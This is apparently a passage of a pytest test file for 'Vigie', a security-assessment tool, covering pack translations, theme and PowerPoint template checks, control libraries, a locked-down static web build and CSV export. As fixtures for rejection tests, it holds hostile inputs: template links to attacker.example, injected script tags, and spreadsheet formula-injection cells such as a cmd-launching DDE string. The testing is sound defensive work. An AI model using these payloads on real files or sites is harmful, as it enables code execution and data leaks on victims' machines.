    assert own["pack.footer"] == "Example team · For the client only"
    french = Texts("fr", ("assess",), **texts_of(pack))
    assert french.tx("pack.presets.ai-attacks.title") == (
        "Robustesse face aux attaques augmentées par l'IA"
    )
    english = Texts("en", ("assess",), **texts_of(pack))
    assert english.tx("pack.presets.ai-attacks.title") == own["pack.presets.ai-attacks.title"]
    page = json.loads(str(french.json()))
    assert page["en"]["pack.name"] == "Example pack" and page["fr"]["pack.name"] == "Pack d'exemple"
    # A pack written in French, with an English locale: French stays the words of the pages
    # in French, English is the English locale's, and a third language falls back to English.
    (pack_dir / "locales" / "en.json").write_text(
        json.dumps({"pack.name": "Example pack, in English", "pack.presets.nope.title": "x"}),
        encoding="utf-8",
    )
    data = manifest(pack_dir)
    data.update(name="Pack d'exemple", default_locale="fr")
    data["locales"] = {"en": "locales/en.json", "xx": "locales/fr.json"}
    write_manifest(pack_dir, data)
    pack = load_pack(pack_dir)
    assert Texts("fr", ("assess",), **texts_of(pack)).tx("pack.name") == "Pack d'exemple"
    assert Texts("en", ("assess",), **texts_of(pack)).tx("pack.name") == (
        "Example pack, in English"
    )
    assert "1 key(s) that neither" in " ".join(pack.warnings)  # no preset 'nope'
    # Its own texts keep the rules of the others: no markup.
    (pack_dir / "locales" / "en.json").write_text(
        json.dumps({"pack.name": "<b>Example</b>"}), encoding="utf-8"
    )
    pack = load_pack(pack_dir)
    assert "pack.name: markup in a text that holds none" in " ".join(pack.warnings)
    assert missing("en", pack.locales["en"], pack.own_texts(), "fr")[0].startswith("pack.")
    assert missing("fr", {}, pack.own_texts(), "fr") == []


def test_a_pack_language_falls_back_to_english_and_layers_over_vigie(pack_dir):
    from vigie.i18n import Texts
    from vigie.packs import texts_of

    (pack_dir / "locales").mkdir(exist_ok=True)
    (pack_dir / "locales" / "xx.json").write_text('{"assess.undo": "[Undo]"}', encoding="utf-8")
    (pack_dir / "locales" / "fr.json").write_text('{"assess.undo": "Revenir"}', encoding="utf-8")
    data = manifest(pack_dir)
    data["locales"] = {"xx": "locales/xx.json", "fr": "locales/fr.json"}
    write_manifest(pack_dir, data)
    pack = load_pack(pack_dir)
    texts = Texts("xx", ("common", "assess"), **texts_of(pack))
    assert texts.lang == "xx" and texts.langs == ("en", "fr", "xx")
    assert texts.tx("assess.undo") == "[Undo]"
    assert texts.tx("assess.pack.files") == "Files to download"  # English, as Vigie has it
    french = Texts("fr", ("assess",), **texts_of(pack))
    assert french.tx("assess.undo") == "Revenir"
    assert french.tx("assess.pack.files") == "Fichiers à télécharger"
    catalog_ = json.loads(str(texts.json()))
    assert catalog_["langs"] == ["en", "fr", "xx"] and catalog_["xx"] == {"assess.undo": "[Undo]"}
    assert catalog_["fr"]["assess.undo"] == "Revenir"
    assert missing("xx", pack.locales["xx"]) and missing("fr", pack.locales["fr"]) == []


@pytest.mark.parametrize(
    ("theme", "message"),
    [
        ({"colors": {"accent": "red"}}, "#rrggbb"),
        ({"colors": {"accent": "#0f766e;}"}}, "#rrggbb"),
        ({"colors": {"background": "#000000"}}, "unknown color"),
        ({"fonts": {"body": "Arial; color: red"}}, "font name"),
        ({"min_font_pt": 3}, "from 7 to 12"),
        ({"min_font_pt": 6}, "from 7 to 12"),
        ({"min_font_pt": 13}, "from 7 to 12"),
        ({"footer": "two\nlines"}, "one line"),
        ({"logo": {"file": "theme/theme.json", "box": [0, 0, 10, 10]}}, "PNG"),
        ({"logo": {"file": "theme/logo.png", "box": [900, 0, 100, 10]}}, "on the 960 x 540"),
        ({"pptx": {"template": "theme/logo.png"}}, ".pptx or .potx"),
        ({"pptx": {"layout": "<script>"}}, "name of a slide layout"),
    ],
)
def test_a_theme_value_vigie_would_not_use_is_refused(theme, message):
    files = {
        "theme/logo.png": (EXAMPLE / "theme" / "logo.png").read_bytes(),
        "theme/theme.json": b"{}",
    }
    with pytest.raises(ThemeError, match=re.escape(message)):
        check_theme(theme, lambda path, limit: files[path])


def test_a_template_must_be_a_powerpoint_file(tmp_path):
    files = {"t.pptx": b"<html>"}
    with pytest.raises(ThemeError, match="not a PowerPoint file"):
        check_theme({"pptx": {"template": "t.pptx"}}, lambda path, limit: files[path])
    files = {"t.pptx": b"PK\x03\x04rest"}
    with pytest.raises(ThemeError, match="not a PowerPoint file"):
        check_theme({"pptx": {"template": "t.pptx"}}, lambda path, limit: files[path])
    files = {"t.pptx": _package()}
    theme = check_theme(
        {"pptx": {"template": "t.pptx", "layout": "Title Only"}}, lambda p, n: files[p]
    )
    assert base64.b64decode(theme["pptx"]["template"]) == files["t.pptx"]
    assert theme["pptx"]["layout"] == "Title Only"
    assert default_theme()["pptx"]["template"] is None
    assert check_theme({"min_font_pt": 12}, lambda p, n: b"")["min_font_pt"] == 12


@pytest.mark.parametrize(
    ("template", "message"),
    [
        (
            _package(master=((REL + "image", "file://attacker.example/share/x.png", "External"),)),
            "links to 'file://attacker.example/share/x.png', outside the file",
        ),
        (
            _package(master=((REL + "hyperlink", "https://example.com/", "External"),)),
            "outside the file",
        ),
        (
            _package(
                master=((REL + "oleObject", "../embeddings/oleObject1.bin", ""),),
                parts={"ppt/embeddings/oleObject1.bin": "ole"},
            ),
            "uses oleObject",
        ),
        (
            _package(
                presentation=(
                    (
                        "http://schemas.microsoft.com/office/2006/relationships/vbaProject",
                        "vbaProject.bin",
                        "",
                    ),
                ),
                parts={"ppt/vbaProject.bin": "vba"},
            ),
            "uses vbaProject",
        ),
        (
            _package(
                master=((REL + "image", "../embeddings/picture.png", ""),),
                parts={"ppt/embeddings/picture.png": "png"},
            ),
            "is an embedded object",
        ),
        (
            _package(
                parts={
                    "[Content_Types].xml": '<Types><Override ContentType="application/vnd.ms-'
                    'powerpoint.presentation.macroEnabled.main+xml"/></Types>'
                }
            ),
            "with macros",
        ),
    ],
)
def test_a_template_may_not_carry_links_objects_or_macros(template, message):
    files = {"t.pptx": template}
    with pytest.raises(ThemeError, match=re.escape(message)):
        check_theme({"pptx": {"template": "t.pptx"}}, lambda path, limit: files[path])


def _without_utf8_names(data: bytes) -> bytes:
    """A .zip of stored entries with the flag that marks their names as UTF-8 taken off."""
    out = bytearray(data)
    for signature, offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        at = out.find(signature)
        while at >= 0:
            flags = struct.unpack_from("<H", out, at + offset)[0]
            struct.pack_into("<H", out, at + offset, flags & ~0x800)
            at = out.find(signature, at + 4)
    return bytes(out)


def test_a_template_s_part_names_read_the_same_everywhere():
    """Two parts whose names differ only by case are one part for Office, which could take the
    one the check did not read; a name neither ASCII nor marked UTF-8 reads differently in
    Python and in the page."""
    master = "ppt/slideMasters/_rels/slideMaster1.xml.rels"
    hostile = _rels((REL + "image", "file://attacker.example/share/x.png", "External"))
    good = zipfile.ZipFile(io.BytesIO(_package())).read(master)
    entries = {master.upper(): hostile.encode()}
    with zipfile.ZipFile(io.BytesIO(_package())) as archive:
        entries.update((name, archive.read(name)) for name in archive.namelist())
    assert entries[master] == good
    with pytest.raises(ThemeError, match="differ only by case"):
        check_template(_zip_of(entries))
    named = _zip_of(
        {**entries_of(_package()), "ppt/media/caf\u00e9.png": b"png"}, zipfile.ZIP_STORED
    )
    check_template(named)  # marked as UTF-8 by zipfile
    with pytest.raises(ThemeError, match="neither ASCII nor marked as UTF-8"):
        check_template(_without_utf8_names(named))


def entries_of(data: bytes) -> dict[str, bytes]:
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        return {name: archive.read(name) for name in archive.namelist()}


def test_a_relationships_part_may_not_declare_a_doctype():
    """As in the parts of a workbook (vigie.safeio.xml_records): an entity is never expanded."""
    rels = _rels((REL + "theme", "../theme/theme1.xml", ""))
    declared = rels.replace("<Relationships", '<!DOCTYPE r [<!ENTITY t "x">]><Relationships', 1)
    template = _package(parts={"ppt/slideMasters/_rels/slideMaster1.xml.rels": declared})
    with pytest.raises(ThemeError, match="declares a DOCTYPE"):
        check_template(template)


def test_the_parts_of_a_template_are_counted_before_it_is_opened(monkeypatch):
    from vigie.packs import theme

    template = _package()
    opened = []

    class Spy(zipfile.ZipFile):
        def __init__(self, *args, **kwargs):
            opened.append(args)
            super().__init__(*args, **kwargs)

    monkeypatch.setattr(theme, "MAX_TEMPLATE_PARTS", 3)
    monkeypatch.setattr(zipfile, "ZipFile", Spy)
    with pytest.raises(ThemeError, match="more than 3 files"):
        check_template(template)
    assert opened == []


def test_what_a_template_drops_is_not_checked():
    # The template's own slides are left out of every report: a link there is no matter.
    template = _package(slide=((REL + "hyperlink", "https://example.com/", "External"),))
    theme = check_theme({"pptx": {"template": "t.pptx"}}, lambda path, limit: template)
    assert theme["pptx"]["template"]


# --------------------------------------------------------------------------- the library


def test_the_library_maps_a_control_before_its_words():
    """The pack's library is a links library: applied as vigie assess --links applies one, it
    finds a control by its wording (plural marks and case aside) and keeps who validated it;
    the wording rules then only propose for what it leaves out."""
    from vigie.assess.links import link_questionnaire, wording_suggestions

    pack = load_pack(EXAMPLE)
    base = pack.questionnaire("short-interview").questionnaire
    base.controls[0] = q.replace(
        base.controls[0], title="Multi-factor authentications for remote access"
    )
    linked, applied = link_questionnaire(
        base, list(pack.library), default_knowledge(), proposals=True
    )
    assert applied.added == 12 and len(applied.unmatched) == 0
    by_id = {control.id: control for control in linked.controls}
    first = by_id["INT.01"].link("M1032")
    assert (first.source, first.status, first.validated_by, first.validated_on) == (
        "library",
        "validated",
        "Security team",
        "2026-11-02",
    )
    assert by_id["INT.03"].link("M1018").notes == "Account management"
    assert by_id["INT.09"].mitigations == ("M1053",)
    suggested = wording_suggestions(linked)
    assert "INT.01" not in suggested  # people's links come first
    # Not in the library: mapped from its words, as before.
    assert all(link.source != "library" for link in by_id["INT.12"].links)


def test_the_library_format_and_the_wide_one(tmp_path):
    """One row per link, with validated_by, validated_on and notes; the wide format of a
    library of wordings (ids in mitigations and techniques) is read as rows of it."""
    wide = tmp_path / "wide.csv"
    wide.write_text(
        "control,mitigations,techniques,validated_by,validated_on,source,notes\n"
        "MFA,M1032 M1026,T1078,Team,2026-01-02,Interview,why\n"
        "Nothing,,,,,,\n",
        encoding="utf-8",
    )
    records = read_links(wide)
    assert [(r.control, r.title, r.target) for r in records] == [
        ("", "MFA", "M1032"),
        ("", "MFA", "M1026"),
        ("", "MFA", "T1078"),
    ]
    assert {(r.source, r.status, r.reviewer, r.date, r.ref, r.notes) for r in records} == {
        ("library", "validated", "Team", "2026-01-02", "Interview", "why")
    }
    with pytest.raises(LinksError, match="names the control"):
        records_from_rows([["label", "mitigations"], ["x", "M1032"]], "lib.csv")
    with pytest.raises(LinksError, match="MITRE id or name"):
        records_from_rows([["control", "owner"], ["x", "y"]], "lib.csv")
    # A library row without a maker comes from the library; one that says it, keeps it.
    rows = read_rows(b"control,target,source\nC1,M1032,\nC2,M1026,expert\n")
    assert [r.source for r in records_from_rows(rows, "lib.csv", library=True)] == [
        "library",
        "expert",
    ]


def test_a_pack_adds_words_without_losing_the_shipped_ones():
    base = raw_keywords()
    extra = {"context": ["copilot"], "mitigations": {"M1053": {"terms": ["restore tests"]}}}
    merged = merge_keywords(base, extra)
    assert "restore tests" in merged["mitigations"]["M1053"]["terms"]
    assert set(base["mitigations"]["M1053"]["terms"]) <= set(
        merged["mitigations"]["M1053"]["terms"]
    )
    assert "copilot" in merged["context"]
    assert base is not merged and "restore tests" not in base["mitigations"]["M1053"]["terms"]
    words = normalized_keywords(merged)
    found = map_questionnaire(
        q.Questionnaire(
            title="t",
            source="t",
            scale=5,
            controls=[q.Control(id="X", title="Quarterly restore tests", domain="")],
        ),
        data=words,
    )[1][0]
    assert found.suggestions[0].mitigation == "M1053"


# --------------------------------------------------------------------------- the page


def test_the_page_carries_the_pack_but_no_more():
    pack = load_pack(EXAMPLE)
    data = payload(q.generic(), pack=pack, mode="web")
    assert data["meta"]["mode"] == "web"
    assert data["pack"]["id"] == "example"
    assert data["theme"]["colors"]["accent"] == "#0f766e"
    assert "page" not in data["theme"]  # the pages' look is in their style sheet
    assert [t["id"] for t in data["templates"]] == ["generic", "short-interview"]
    assert len(data["library"]) == 12 and data["library"][0]["validated_by"] == "Security team"
    assert data["downloads"][0]["name"] == "interview-guide.md"
    assert set(data["variants"]["atlas"]) == {"default", "ai_offense"}
    # Without a pack, the page carries what it did before packs.
    plain = payload(q.generic())
    assert plain["pack"] is None and plain["library"] == [] and plain["templates"] == []
    assert plain["variants"] == {} and plain["downloads"] == []
    from vigie.packs.theme import report_theme

    assert plain["theme"] == report_theme(default_theme())
    with pytest.raises(ValueError):
        payload(q.generic(), mode="server")


def test_only_the_scripts_of_the_page_may_run():
    html = render_html(assess(q.generic()))
    policy = re.search(r'Content-Security-Policy" content="([^"]+)"', html).group(1)
    sources = re.search(r"script-src ([^;]+)", policy).group(1).split()
    assert sources == script_hashes(html)
    assert "'unsafe-inline'" not in re.search(r"script-src [^;]+", policy).group(0)
    assert len(sources) == len(re.findall(r"<script(?![^>]*type=)[^>]*>", html)) == 4


@pytest.mark.parametrize(
    "intruder",
    [
        "<script>alert(1)</script>",
        '<SCRIPT type="text/javascript">alert(1)</SCRIPT>',
        '<script id="vigie-page">alert(1)</script>',  # a page script twice
        '<script id="vigie-boot" src="https://attacker.example/x.js"></script>',
        "<script>alert(1)",  # left open
        "<script>alert(1)</script\t\n bar>",  # ended as a browser ends it
        '<script id="vigie-page">alert(1)</SCRIPT foo="1">',
    ],
)
def test_a_script_that_is_not_the_page_s_own_is_never_allowed(intruder):
    html = render_html(assess(q.generic()))
    own = re.findall(r'<script id="(vigie-[a-z]+)">', html)
    assert own == ["vigie-boot", "vigie-shared", "vigie-restitution", "vigie-page"]
    marked = html.replace(re.search(r"script-src ([^;]+);", html).group(1), CSP_MARK, 1)
    assert with_script_hashes(marked) == html
    tampered = marked.replace("<body>", "<body>" + intruder, 1)
    with pytest.raises(ValueError, match="script"):
        with_script_hashes(tampered)
    with pytest.raises(ValueError, match="script"):
        content_security_policy(tampered)


def test_the_web_build_writes_a_closed_static_site(tmp_path):
    pack = load_pack(EXAMPLE)
    preset = next(p for p in pack.presets if p.id == "ransomware-review")
    site = build(tmp_path / "site", pack, None, preset)
    html = site.index.read_text(encoding="utf-8")
    assert "connect-src 'none'" in site.csp and "frame-ancestors 'self'" in site.csp
    assert site.csp == content_security_policy(html)
    headers = (tmp_path / "site" / "_headers").read_text(encoding="utf-8")
    assert "Content-Security-Policy: " + site.csp in headers
    assert 'add_header Referrer-Policy "no-referrer" always;' in (
        tmp_path / "site" / "security-headers.conf"
    ).read_text(encoding="utf-8")
    assert (tmp_path / "site" / "robots.txt").read_text() == "User-agent: *\nDisallow: /\n"
    data = json.loads(html.split('id="vigie-data">')[1].split("</script>")[0])
    assert data["meta"]["rule"] == "weakest"
    assert data["profile"]["sector"] == "financial"
    assert all(c["maturity"] is None for c in data["controls"])
    # The page asks for nothing on the network.
    script = "".join(re.findall(r"<script(?![^>]*type=)[^>]*>(.*?)</script>", html, re.S))
    assert not re.search(r"\b(fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon)\s*\(", script)


@pytest.mark.skipif(os.name == "nt", reason="links and modes of POSIX")
def test_the_web_build_replaces_its_files_and_lets_the_server_read_them(tmp_path):
    """A link planted at index.html is replaced, its target untouched; every file is 0644
    whatever the umask, since the web server reads them as a user of its own."""
    site = tmp_path / "site"
    site.mkdir()
    target = tmp_path / "authorized_keys"
    target.write_text("key", encoding="utf-8")
    (site / "index.html").symlink_to(target)
    previous = os.umask(0o077)
    try:
        built = build(site)
    finally:
        os.umask(previous)
    assert target.read_text(encoding="utf-8") == "key"
    assert not (site / "index.html").is_symlink()
    assert len(built.files) == 5
    for path in built.files:
        assert stat.S_IMODE(path.lstat().st_mode) == 0o644, path
    assert sorted(p.name for p in site.iterdir()) == sorted(p.name for p in built.files)


def _page_data(html: str) -> dict:
    return json.loads(html.split('id="vigie-data">')[1].split("</script>")[0])


@pytest.mark.skipif(os.name == "nt", reason="owners and modes of POSIX")
def test_the_web_build_writes_into_a_server_s_shared_document_root(tmp_path, monkeypatch):
    """The site may go to a document root of the server's user that others write to (2775
    www-data): its files are public and replace what is there, never following a link."""
    root = tmp_path / "html"
    root.mkdir()
    root.chmod(0o777)
    real = os.lstat

    def lstat(path, *args, **kwargs):  # the folder belongs to another user
        info = real(path, *args, **kwargs)
        if Path(path) == root:
            fields = list(info)
            fields[stat.ST_UID] = os.geteuid() + 1
            return os.stat_result(fields)
        return info

    monkeypatch.setattr(os, "lstat", lstat)
    assert build(root).index.read_text(encoding="utf-8").startswith("<!doctype html>")
    with pytest.raises(safeio.UnsafeFolder, match="belongs to another user"):
        build(root / "vigie")  # Vigie makes no folder in a folder others can write to


@pytest.mark.skipif(os.name == "nt", reason="owners and modes of POSIX")
def test_vigie_web_build_writes_into_a_shared_document_root(tmp_path, monkeypatch):
    """The command, not only build(): -o may name a docroot of another user that others
    write to (2775 nobody:nogroup, root:www-data)."""
    root = tmp_path / "html"
    root.mkdir()
    root.chmod(0o2777)
    real = os.lstat

    def lstat(path, *args, **kwargs):
        info = real(path, *args, **kwargs)
        if Path(path) == root:
            fields = list(info)
            fields[stat.ST_UID] = os.geteuid() + 1
            return os.stat_result(fields)
        return info

    monkeypatch.setattr(os, "lstat", lstat)
    assert run("web", "build", "-o", str(root)) == 0
    assert (root / "index.html").is_file()
    assert run("web", "build", "-o", str(root / "made" / "site")) == 2  # not inside it


@pytest.mark.skipif(os.name == "nt", reason="modes of POSIX")
def test_the_folders_the_web_build_makes_are_open_to_the_server(tmp_path):
    """A folder made for the site is 0755 whatever the umask: nginx can read the 0644 files."""
    previous = os.umask(0o077)
    try:
        build(tmp_path / "www" / "site")
    finally:
        os.umask(previous)
    for folder in (tmp_path / "www", tmp_path / "www" / "site"):
        assert stat.S_IMODE(folder.lstat().st_mode) == 0o755, folder


def test_the_web_build_maps_a_pack_questionnaire_as_assess_does(tmp_path):
    from vigie.assess.links import link_questionnaire

    pack = load_pack(EXAMPLE)
    preset = next(p for p in pack.presets if p.id == "ai-attacks")
    questionnaire = pack.questionnaire(preset.questionnaire).questionnaire
    site = build(tmp_path / "site", pack, questionnaire, preset)
    data = _page_data(site.index.read_text(encoding="utf-8"))
    expected, _ = link_questionnaire(
        questionnaire, list(pack.library), default_knowledge(), proposals=True
    )
    assert [(c["mitigations"], c["techniques"]) for c in data["controls"]] == [
        (list(c.mitigations), list(c.techniques)) for c in expected.controls
    ]
    library = [c for c in data["controls"] if any(k["source"] == "library" for k in c["links"])]
    assert len(library) == 10
    first = data["controls"][0]["links"][0]
    assert (first["source"], first["validated_by"]) == ("library", "Security team")
    assert not any("maps to no MITRE" in w for w in data["warnings"])
    # Without a pack questionnaire the generic one is already mapped: nothing is proposed.
    plain = _page_data(build(tmp_path / "plain").index.read_text(encoding="utf-8"))
    assert not any("suggested" in c for c in plain["controls"])
    assert not any(k["source"] == "library" for c in plain["controls"] for k in c["links"])


@pytest.mark.parametrize(
    ("sector", "key"),
    [("financial", "financial"), ("Healthcare", "healthcare"), (" health ", "healthcare")],
)
def test_a_preset_sector_is_read_as_its_key(pack_dir, sector, key):
    data = manifest(pack_dir)
    data["presets"][0]["sector"] = sector
    write_manifest(pack_dir, data)
    pack = load_pack(pack_dir)
    assert pack.presets[0].sector == key
    assert pack.describe()["presets"][0]["sector"] == key


def test_a_preset_sector_attack_does_not_know_is_reported(pack_dir, capsys):
    data = manifest(pack_dir)
    data["presets"][0]["sector"] = "Mars"
    write_manifest(pack_dir, data)
    assert load_pack(pack_dir).presets[0].sector == "Mars"
    assert run("pack", "check", str(pack_dir), "--strict") == 1
    assert "unknown sector 'Mars'" in capsys.readouterr().out


API_HARNESS = """
const fs = require("fs");
const html = fs.readFileSync(process.argv[2], "utf8");
const input = JSON.parse(fs.readFileSync(process.argv[3], "utf8"));
const data = html.split('id="vigie-data">')[1].split("</script>")[0];
const script = /<script id="vigie-page">\\r?\\n([\\s\\S]*?)<\\/script>/.exec(html)[1];
const window = { __vigieAssessTest: function (api) {
  process.stdout.write(JSON.stringify({
    normalized: (input.texts || []).map(api.normalizeText),
    profiles: (input.presets || []).map(api.presetProfile),
    cells: (input.cells || []).map(api.csvCell),
    parsed: input.csv ? api.parseCsv(input.csv) : null,
    read: input.rows
      ? api.fromRows(input.rows).controls.map(c => [c.title, c.domain, c.notes]) : null
  }));
} };
const document = { getElementById: () => ({ textContent: data }) };
new Function("window", "document", script)(window, document);
"""


def _page_api(tmp_path: Path, html: str, **inputs) -> dict:
    """What the page's own functions give for ``inputs``, run in Node."""
    page, harness, data = tmp_path / "api.html", tmp_path / "api.js", tmp_path / "api.json"
    page.write_text(html, encoding="utf-8")
    harness.write_text(API_HARNESS, encoding="utf-8")
    data.write_text(json.dumps(inputs), encoding="utf-8")
    out = subprocess.run(
        [NODE, str(harness), str(page), str(data)],
        capture_output=True,
        encoding="utf-8",  # Node writes UTF-8; Windows would read its own code page
        check=True,
        timeout=60,
    )
    return json.loads(out.stdout)


@pytest.mark.skipif(NODE is None, reason="needs Node.js")
def test_a_preset_gives_the_page_the_profile_python_gives(tmp_path):
    presets = [
        {"sector": "financial", "groups": []},
        {"sector": "financial", "groups": ["APT29", " fin7 "]},
        {"sector": "", "groups": ["Cozy Bear", "G0016"]},
        {"sector": "", "groups": []},
    ]
    html = render_html(assess(q.generic()), pack=load_pack(EXAMPLE))
    got = _page_api(tmp_path, html, presets=presets)["profiles"]
    knowledge = default_knowledge()
    for preset, page in zip(presets, got, strict=True):
        if not (preset["sector"] or preset["groups"]):
            assert page is None
            continue
        profile = knowledge.profile(preset["sector"], preset["groups"])
        if profile.sector:
            assert page == {"sector": profile.sector, "groups": []}
        else:
            assert page == {"sector": None, "groups": sorted(profile.groups)}
    assert len(got[1]["groups"]) > len(knowledge.profile("financial").groups)


@pytest.mark.skipif(NODE is None, reason="needs Node.js")
def test_the_page_normalizes_wordings_as_python_does(tmp_path):
    texts = [
        "Sauvegardes hors-ligne testées",
        "Réseaux SÉGMENTÉS",
        "a\u20d7b",  # a combining mark beyond U+036F, between two letters
        "x\u1dc4y z\u0483w",
        "\uff26\uff55\uff4c\uff4c \ufb01 ligature",  # fullwidth letters, a ligature
        "İstanbul ǅ",
        "  multi-FACTOR authentications for remote access! ",
    ]
    html = render_html(assess(q.generic()))
    assert _page_api(tmp_path, html, texts=texts)["normalized"] == [normalize(t) for t in texts]


HOSTILE_CELLS = [
    '=HYPERLINK("http://attacker.example/","x")',
    "+1+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1)",
    "\tTabbed",
    "\rReturn",
    "'=already quoted",
    "''+twice",
    "'not a formula",
    "Plain text",
    "a = b",
]


def test_csv_exports_never_start_a_cell_with_a_formula(tmp_path):
    controls = [
        q.Control(f"C{n}", text, domain=text, mitigations=("M1032",), notes=text)
        for n, text in enumerate(HOSTILE_CELLS)
    ]
    questionnaire = q.Questionnaire(controls, title="t")
    text = q.to_csv(questionnaire)
    cells = [cell for row in csv_rows(text) for cell in row]
    assert not [c for c in cells if safeio.formula_like(c)]
    assert "'=HYPERLINK" in text and "'@SUM(1)" in text
    back = q.parse_csv(text)
    assert [c.title for c in back.controls] == [t.strip() for t in HOSTILE_CELLS]
    assert [c.notes for c in back.controls] == [t.strip() for t in HOSTILE_CELLS]
    # vigie assess --map writes questionnaire-mapped.csv the same way.
    answers = tmp_path / "answers.csv"
    answers.write_text(
        'id,control,maturity\nA,"=HYPERLINK(""http://x/"")",3\nB,MFA for remote access,2\n'
    )
    code = run("assess", str(answers), "--map", "-o", str(tmp_path / "out"), "--no-open")
    assert code == 0
    mapped = tmp_path / "out" / "questionnaire-mapped.csv"
    first = csv_rows(mapped.read_text(encoding="utf-8-sig"))[1]
    assert first[2] == '\'=HYPERLINK("http://x/")'
    assert q.load(mapped).controls[0].title == '=HYPERLINK("http://x/")'


def test_a_library_reads_back_the_cells_the_page_exports(tmp_path):
    path = tmp_path / "lib.csv"
    path.write_text(
        safeio.csv_text(
            [
                ["control", "title", "target", "notes"],
                ["C1", "=cmd|' /C calc'!A0", "M1032", "@note"],
            ]
        ),
        encoding="utf-8",
    )
    assert "'=cmd" in path.read_text(encoding="utf-8")
    (record,) = read_links(path)
    assert record.title == "=cmd|' /C calc'!A0" and record.notes == "@note"


def csv_rows(text: str) -> list[list[str]]:
    import csv

    return list(csv.reader(io.StringIO(text)))


@pytest.mark.skipif(NODE is None, reason="needs Node.js")
def test_the_page_writes_and_reads_csv_cells_as_python_does(tmp_path):
    """The page's csvCell and parseCsv follow vigie.safeio: csv_text writes, read_csv reads
    back, cell for cell."""
    html = render_html(assess(q.generic()))
    cells = [*HOSTILE_CELLS, "'=already", "''@twice", "=", "'", "\uff1dfull width", " \t-1"]
    rows = [["id", "domain", "control", "notes", "mitigations"]]
    rows += [[f"C{n}", t, t, t, "M1032"] for n, t in enumerate(cells)]
    text = safeio.csv_text(rows)
    got = _page_api(tmp_path, html, cells=cells, csv=text)
    # One cell as the page writes it is one cell of csv_text's line.
    assert got["cells"] == [safeio.csv_text([[cell]])[:-1] for cell in cells]
    # Read back: the cells Vigie neutralized come back as they were, as read_csv gives them.
    assert got["parsed"] == safeio.read_csv(text)
    assert [row[2] for row in got["parsed"][1:]] == cells


def test_only_an_export_of_the_answers_marks_them_saved():
    script = (ROOT / "src" / "vigie" / "report" / "templates" / "_assess.js.j2").read_text()
    download = script.split("function download(", 1)[1].split("\n  }\n", 1)[0]
    assert "dirty" not in download  # a pack's file, a report or a library keeps the answers unsaved
    export_csv = script.split("function exportCsv(", 1)[1].split("\n  }\n", 1)[0]
    assert "state.dirty = false" in export_csv
    json_export = next(line for line in script.splitlines() if 'kind === "json"' in line)
    assert "state.dirty = false" in json_export
    for name in ("exportLibrary", "exportMarkdown", "exportReport"):
        body = script.split(f"function {name}(", 1)[1].split("\n  }\n", 1)[0]
        assert "dirty" not in body, name


def test_the_catalog_lists_what_a_translator_needs():
    """vigie pack messages: every key a pack can give, with its English, and the texts a
    locale already has kept; missing() is what a language would still show in English."""
    full = catalog({"assess.undo": "[Undo]", "assess.pack.files": "<b>bad</b>", "_name": "Xx"})
    assert full["assess.undo"] == "[Undo]" and full["_name"] == "Xx"
    assert full["assess.pack.files"] == ""  # a text that fails the checks is not kept
    assert full["assess.pack.controls"] == {"one": "", "other": ""}
    assert full["_english"]["assess.pack.controls"]["other"] == "{n} controls"
    assert full["_english"]["assess.report.easiest"] == "The easiest way through"
    assert {"app.", "report.", "tour.", "glossary.", "common."} <= {
        key.split(".", 1)[0] + "." for key in full if not key.startswith("_")
    }
    assert "assess.undo" not in missing("xx", {"assess.undo": "x"})
    assert "assess.pack.files" in missing("xx", {})
    assert missing("fr", {}) == [] and missing("en", {}) == []
    # A pack's own texts, with --pack: the manifest's words as their English.
    own = load_pack(EXAMPLE).own_texts()
    mine = catalog({"pack.name": "Mon pack"}, own=own)
    assert mine["pack.name"] == "Mon pack" and mine["pack.presets.ai-attacks.title"] == ""
    assert mine["_english"]["pack.downloads.1.title"] == "Interview guide"
    assert missing("fr", {}, own) == sorted(own) and missing("en", {}, own) == []


I18N_HARNESS = """
const fs = require("fs");
const html = fs.readFileSync(process.argv[2], "utf8");
const block = id => html.split('id="' + id + '">')[1].split("</script>")[0];
const shared = /<script id="vigie-shared">\\r?\\n([\\s\\S]*?)<\\/script>/.exec(html)[1];
const i18n = shared.split("var VigieShared")[0] + "; return VigieI18n;";
const root = { setAttribute() {} };
const document = {
  getElementById: id =>
    (id === "vigie-i18n" || id === "vigie-sources" ? { textContent: block(id) } : null),
  querySelectorAll: () => [], documentElement: root,
};
const VigieI18n = new Function("document", "localStorage", i18n)(document, undefined);
const script = /<script id="vigie-page">\\r?\\n([\\s\\S]*?)<\\/script>/.exec(html)[1];
const window = { __vigieAssessTest: function (api) {
  const controls = api.DATA.templates[1].controls.map(
    c => Object.assign({}, c, {mitigations: [], techniques: [], links: [], standby: []}));
  const report = api.applyLibrary(api.DATA.library, controls);
  const mapped = api.mapControls(controls);
  process.stdout.write(JSON.stringify({
    lang: VigieI18n.lang(), langs: VigieI18n.langs(),
    undo: VigieI18n.t("assess.undo"), files: VigieI18n.t("assess.pack.files"),
    one: VigieI18n.t("assess.pack.controls", {n: 0}),
    many: VigieI18n.t("assess.pack.controls", {n: 2}),
    added: report.added, mapped: mapped,
    first: controls[0].links[0], int09: controls[8].mitigations
  }));
} };
const page = { getElementById: () => ({ textContent: block("vigie-data") }) };
new Function("window", "document", script)(window, page);
"""


@pytest.mark.skipif(NODE is None, reason="needs Node.js")
@pytest.mark.parametrize(("lang", "one"), [("fr", "[one 0]"), ("xx", "[many 0]")])
def test_the_page_speaks_the_pack_language(tmp_path, pack_dir, lang, one):
    """A pack's texts reach the page's catalog: over Vigie's in French, as a language of
    their own otherwise; the page applies the pack's library to a questionnaire it starts
    from, keeping who validated each link."""
    (pack_dir / "locales").mkdir(exist_ok=True)
    (pack_dir / "locales" / f"{lang}.json").write_text(
        json.dumps(
            {
                "assess.undo": "[Undo]",
                "assess.pack.controls": {"one": "[one {n}]", "other": "[many {n}]"},
            }
        ),
        encoding="utf-8",
    )
    data = manifest(pack_dir)
    data["locales"] = {lang: f"locales/{lang}.json"}
    data["default_locale"] = lang
    write_manifest(pack_dir, data)
    pack = load_pack(pack_dir)
    page = tmp_path / "page.html"
    page.write_text(render_html(assess(q.generic()), lang=pack.lang, pack=pack), encoding="utf-8")
    harness = tmp_path / "harness.js"
    harness.write_text(I18N_HARNESS, encoding="utf-8")
    out = subprocess.run(
        [NODE, str(harness), str(page)],
        capture_output=True,
        encoding="utf-8",  # Node writes UTF-8; Windows would read its own code page
        check=False,
        timeout=60,
    )
    assert out.returncode == 0, out.stderr
    got = json.loads(out.stdout)
